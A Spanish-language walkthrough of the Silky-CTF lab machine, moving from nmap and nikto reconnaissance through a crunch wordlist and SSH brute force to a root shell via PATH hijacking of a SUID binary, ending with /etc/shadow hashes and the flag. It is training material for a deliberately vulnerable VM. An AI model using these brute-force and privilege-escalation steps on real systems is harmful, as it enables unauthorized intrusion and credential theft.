Con un primer escaneo vemos que tiene los puertos 22 y 80:

	root@kali:~# nmap -p- 172.31.255.104
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-05-25 19:46 CEST
	Nmap scan report for 172.31.255.104
	Host is up (0.000083s latency).
	Not shown: 65533 closed ports
	PORT   STATE SERVICE
	22/tcp open  ssh
	80/tcp open  http
	MAC Address: 08:00:27:53:25:70 (Oracle VirtualBox virtual NIC)

	Nmap done: 1 IP address (1 host up) scanned in 3.76 seconds

Con la opción -A encontramos dentro de robots.txt "notes.txt":

	root@kali:~# nmap -A 172.31.255.104
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-05-25 19:47 CEST
	Nmap scan report for 172.31.255.104
	Host is up (0.00060s latency).
	Not shown: 998 closed ports
	PORT   STATE SERVICE VERSION
	22/tcp open  ssh     OpenSSH 7.4p1 Debian 10+deb9u6 (protocol 2.0)
	80/tcp open  http    Apache httpd 2.4.25 ((Debian))
	| http-robots.txt: 1 disallowed entry 
	|_/notes.txt
	|_http-server-header: Apache/2.4.25 (Debian)
	|_http-title: Apache2 Debian Default Page: It works
	MAC Address: 08:00:27:53:25:70 (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.60 ms 172.31.255.104

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 8.21 seconds


En notes.txt encontramos lo siguiente:

	root@kali:~# curl http://172.31.255.104/notes.txt
	Ich muss unbedingt das Passwort aus der Seite entfernen, immerhin fehlen die letzten 2 Zeichen. Aber trotzdem.
	I absolutely have to remove the password from the page, after all, the last 2 characters are missing. But still.


Con nikto:

	root@kali:~# nikto --host http://172.31.255.104
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.104
	+ Target Hostname:    172.31.255.104
	+ Target Port:        80
	+ Start Time:         2019-05-25 19:49:21 (GMT2)
	---------------------------------------------------------------------------
	+ Server: Apache/2.4.25 (Debian)
	+ Server leaks inodes via ETags, header found with file /, fields: 0x29fd 0x58673591412c9 
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ No CGI Directories found (use '-C all' to force check all possible dirs)
	+ Entry '/notes.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Allowed HTTP Methods: OPTIONS, HEAD, GET, POST 
	+ OSVDB-3092: /manual/: Web server manual found.
	+ OSVDB-3268: /manual/images/: Directory indexing found.
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ /notes.txt: This might be interesting...
	+ 7536 requests: 0 error(s) and 10 item(s) reported on remote host
	+ End Time:           2019-05-25 19:49:32 (GMT2) (11 seconds)
	---------------------------------------------------------------------------
	+ 1 host(s) tested

Con osmodeus hacemos bruteforce de los directorios web:

	[19:51:59] 200 -   10KB - /index.html
	[19:51:59] 200 -  626B  - /manual/index.html
	[19:51:59] 301 -  317B  - /manual  ->  http://172.31.255.104/manual/
	[19:52:01] 200 -   92B  - /robots.txt
	/script.js (Status: 200)


Si accedemos script.js nos aparece un posible password:

	root@kali:~# curl http://172.31.255.104/script.js
	//  s1lKy 

Ahora que tenemos el password, vamos a crear una wordlist con la información que hemos obtenido anteriormente:

	crunch 7 7 -t s1lKy@@ -f /usr/share/rainbowcrack/charset.txt ascii-32-95 -o /tmp/pwd.lst

Y utilizamos nmap para realizar el bruteforce:

	$ nmap -p 22 --script ssh-brute --script-args userdb=/tmp/which_one_lol.lst,passdb=/tmp/pwd.lst,ssh-brute.timeout=4s,brute.firstonly=true 172.31.255.104

Y ya lo tenemos:

	PORT   STATE SERVICE
	22/tcp open  ssh
	| ssh-brute: 
	|   Accounts: 
	|     silky:s1lKy#5 - Valid credentials
	|_  Statistics: Performed 309 guesses in 115 seconds, average tps: 2.6


Ahora si accedemos por ssh y buscamos binarios SUID:


	silky@Silky-CTF:~$ find / -perm -u=s -type f 2>/dev/null
	/bin/su
	/bin/ping
	/bin/mount
	/bin/umount
	/bin/ntfs-3g
	/bin/fusermount
	/usr/bin/newgrp
	/usr/bin/sky
	/usr/bin/chfn
	/usr/bin/passwd
	/usr/bin/pkexec
	/usr/bin/gpasswd
	/usr/bin/chsh
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/openssh/ssh-keysign
	/usr/lib/spice-gtk/spice-client-glib-usb-acl-helper
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/xorg/Xorg.wrap
	/usr/sbin/pppd
	silky@Silky-CTF:~$ 

Encontramos sky:

	silky@Silky-CTF:~$ /usr/bin/sky
	Seide ist ein tierischer Faserstoff. Sie wird aus den Kokons der Seidenraupe, der Larve des Seidenspinners, gewonnen. 
	gezeichnet:
	root

Si miramos dentro del binario, vemos que utiliza el binario whoami sin el path absoluto:

	silky@Silky-CTF:~$ strings /usr/bin/sky | more
	/lib64/ld-linux-x86-64.so.2
	04I0KBY
	libc.so.6
	system
	__cxa_finalize
	__libc_start_main
	_ITM_deregisterTMCloneTable
	__gmon_start__
	_Jv_RegisterClasses
	_ITM_registerTMCloneTable
	GLIBC_2.2.5
	AWAVA
	AUATL
	[]A\A]A^A_
	echo 'Seide ist ein tierischer Faserstoff. Sie wird aus den Kokons der Seidenraupe, der Larve des Seidenspinners, gewonnen. 
	gezeichnet:';   whoami
	;*3$"

Primeramente copiamos verificamos el path actual:

	silky@Silky-CTF:~$ echo $PATH
	/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

Copiamos el binario sh a tmp como si fuera whoami (con bash lo había probado y no ha funcionado):

	cp /bin/sh /tmp/whoami

Modificamos  el path, priorizando el directorio /tmp por encima de los demás:

	silky@Silky-CTF:/tmp$ export PATH="/tmp:$PATH"

Y ejecutamos el binario sky nuevamente:


	silky@Silky-CTF:~$ sky 
	Seide ist ein tierischer Faserstoff. Sie wird aus den Kokons der Seidenraupe, der Larve des Seidenspinners, gewonnen. 
	gezeichnet:
	# 

Si verificamos con que usuario se esta ejecutando, nos aparece el usuario silky, pero estamos dentro del grupo root:
	# id
	uid=1000(silky) gid=1000(silky) euid=0(root) groups=1000(silky),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),108(netdev),113(bluetooth),114(lpadmin),119(scanner)

Por ejemplo podemos leer el fichero shadow:

	# cat /etc/shadow
	root:$6$GSQWr3Td$Okl1icmG0OHb2PHx2w1Ed2eo6rxZVFWgdWTXc7Y9abxoOa3rm./YF3ukdtguEjnxEs1YwQqgUkKHiFFf4Ogy.0:18000:0:99999:7:::
	daemon:*:17999:0:99999:7:::
	bin:*:17999:0:99999:7:::
	sys:*:17999:0:99999:7:::
	sync:*:17999:0:99999:7:::
	games:*:17999:0:99999:7:::
	man:*:17999:0:99999:7:::
	lp:*:17999:0:99999:7:::
	mail:*:17999:0:99999:7:::
	news:*:17999:0:99999:7:::
	uucp:*:17999:0:99999:7:::
	proxy:*:17999:0:99999:7:::
	www-data:*:17999:0:99999:7:::
	backup:*:17999:0:99999:7:::
	list:*:17999:0:99999:7:::
	irc:*:17999:0:99999:7:::
	gnats:*:17999:0:99999:7:::
	nobody:*:17999:0:99999:7:::
	systemd-timesync:*:17999:0:99999:7:::
	systemd-network:*:17999:0:99999:7:::
	systemd-resolve:*:17999:0:99999:7:::
	systemd-bus-proxy:*:17999:0:99999:7:::
	_apt:*:17999:0:99999:7:::
	dnsmasq:*:18000:0:99999:7:::
	avahi-autoipd:*:18000:0:99999:7:::
	messagebus:*:18000:0:99999:7:::
	usbmux:*:18000:0:99999:7:::
	geoclue:*:18000:0:99999:7:::
	speech-dispatcher:!:18000:0:99999:7:::
	sshd:*:18000:0:99999:7:::
	rtkit:*:18000:0:99999:7:::
	pulse:*:18000:0:99999:7:::
	avahi:*:18000:0:99999:7:::
	colord:*:18000:0:99999:7:::
	saned:*:18000:0:99999:7:::
	Debian-gdm:*:18000:0:99999:7:::
	hplip:*:18000:0:99999:7:::
	silky:$6$bXOusXpW$pes0MyyuWE/v7NhvmYBRyfnFstnOwQSpX4gwuvfR2CS9Magmi3/obU3UvCpH6PV/akJYr6uFlOBe8Ie2y5o.G0:18000:0:99999:7:::


Y podemos acceder al directorio root y leer la bandera:

	# cd /root
	# ls
	flag.txt
	# ls -liath
	total 32K
	  243 drwx------  4 root root  4.0K Apr 14 04:03 .
	 5187 -rw-r--r--  1 root silky 1.1K Apr 14 04:03 flag.txt
	  111 -rw-------  1 root root  1000 Apr 14 03:21 .bash_history
	26798 drwxr-xr-x  2 root root  4.0K Apr 14 02:32 .nano
	32787 drwx------  2 root root  4.0K Apr 14 02:10 .cache
	    2 drwxr-xr-x 23 root root  4.0K Apr 14 02:07 ..
	  613 -rw-r--r--  1 root root   148 Aug 17  2015 .profile
	  614 -rw-r--r--  1 root root   570 Jan 31  2010 .bashrc
	# cat flag.txt
	███████╗██╗██╗     ██╗  ██╗██╗   ██╗      ██████╗████████╗███████╗
	██╔════╝██║██║     ██║ ██╔╝╚██╗ ██╔╝     ██╔════╝╚══██╔══╝██╔════╝
	███████╗██║██║     █████╔╝  ╚████╔╝█████╗██║        ██║   █████╗  
	╚════██║██║██║     ██╔═██╗   ╚██╔╝ ╚════╝██║        ██║   ██╔══╝  
	███████║██║███████╗██║  ██╗   ██║        ╚██████╗   ██║   ██║     
	╚══════╝╚═╝╚══════╝╚═╝  ╚═╝   ╚═╝         ╚═════╝   ╚═╝   ╚═╝     
		                                                          


	flag: 489ca3ccb71640cce1a618a5dea48c25



	Congrats ;)
